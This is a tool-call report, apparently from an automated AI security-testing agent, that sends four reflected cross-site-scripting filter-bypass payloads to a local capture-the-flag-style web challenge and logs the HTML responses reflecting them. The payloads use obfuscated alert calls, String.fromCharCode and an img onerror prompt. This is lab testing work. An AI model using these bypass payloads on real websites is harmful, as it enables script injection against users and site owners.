# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: batch_bypass_variants
- **Call ID**: 3KtIoVe8FoDgduap0b9bC0FtXD2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32863
concurrent: 1
delay-seconds: 0
https: "no"
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Csvg%20onload%3Dal%26%23101%3Bert%28%27XSS%27%29%3E
    /page?name=%3Csvg%20onload%3Dwindow%5B%27al%26%23101%3Bert%27%5D%28%27XSS%27%29%3E
    /page?name=%3Csvg%20onload%3Dwindow%5BString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%5D%28%27XSS%27%29%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3Dprompt%28%27XSS%27%29%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 1, Delay: 0.00s, Timeout: 10s
[info] Starting sequential batch requests...
[info] [1/4] /page?name=%3Csvg%20onload%3Dal%26%23101%3Bert%28%27XSS%27%29%3E -> Status: 200, Size: 920 bytes
[info] [2/4] /page?name=%3Csvg%20onload%3Dwindow%5B%27al%26%23101%3Bert%27%5D%28%27XSS%27%29%3E -> Status: 200, Size: 930 bytes
[info] [3/4] /page?name=%3Csvg%20onload%3Dwindow%5BString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%5D%28%27XSS%27%29%3E -> Status: 200, Size: 956 bytes
[info] [4/4] /page?name=%3Cimg%20src%3Dx%20onerror%3Dprompt%28%27XSS%27%29%3E -> Status: 200, Size: 922 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-96620680.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3Csvg%20onload%3Dal%26%23101%3Bert%28%27XSS%27%29%3E
Status: 200
Size: 920 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 12 Dec 2026 00:43:33 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss4.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <svg onload=al&#101;ert('XSS')>>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Csvg%20onload%3Dwindow%5B%27al%26%23101%3Bert%27%5D%28%27XSS%27%29%3E
Status: 200
Size: 930 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 12 Dec 2026 00:43:33 GMT
Content-Length: 930


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss4.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <svg onload=window['al&#101;ert']('XSS')>>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg%20onload%3Dwindow%5BString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%5D%28%27XSS%27%29%3E
Status: 200
Size: 956 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 12 Dec 2026 00:43:33 GMT
Content-Length: 956


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss4.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <svg onload=window[String.fromCharCode(97,108,101,114,116)]('XSS')>>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3Dprompt%28%27XSS%27%29%3E
Status: 200
Size: 922 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 12 Dec 2026 00:43:33 GMT
Content-Length: 922


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss4.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <img src=x onerror=prompt('XSS')>>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3Csvg%20onload%3Dal%26%23101%3Ber...   200      920       
[info] 2      /page?name=%3Csvg%20onload%3Dwindow%5B%27al%2...   200      930       
[info] 3      /page?name=%3Csvg%20onload%3Dwindow%5BString....   200      956       
[info] 4      /page?name=%3Cimg%20src%3Dx%20onerror%3Dpromp...   200      922       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
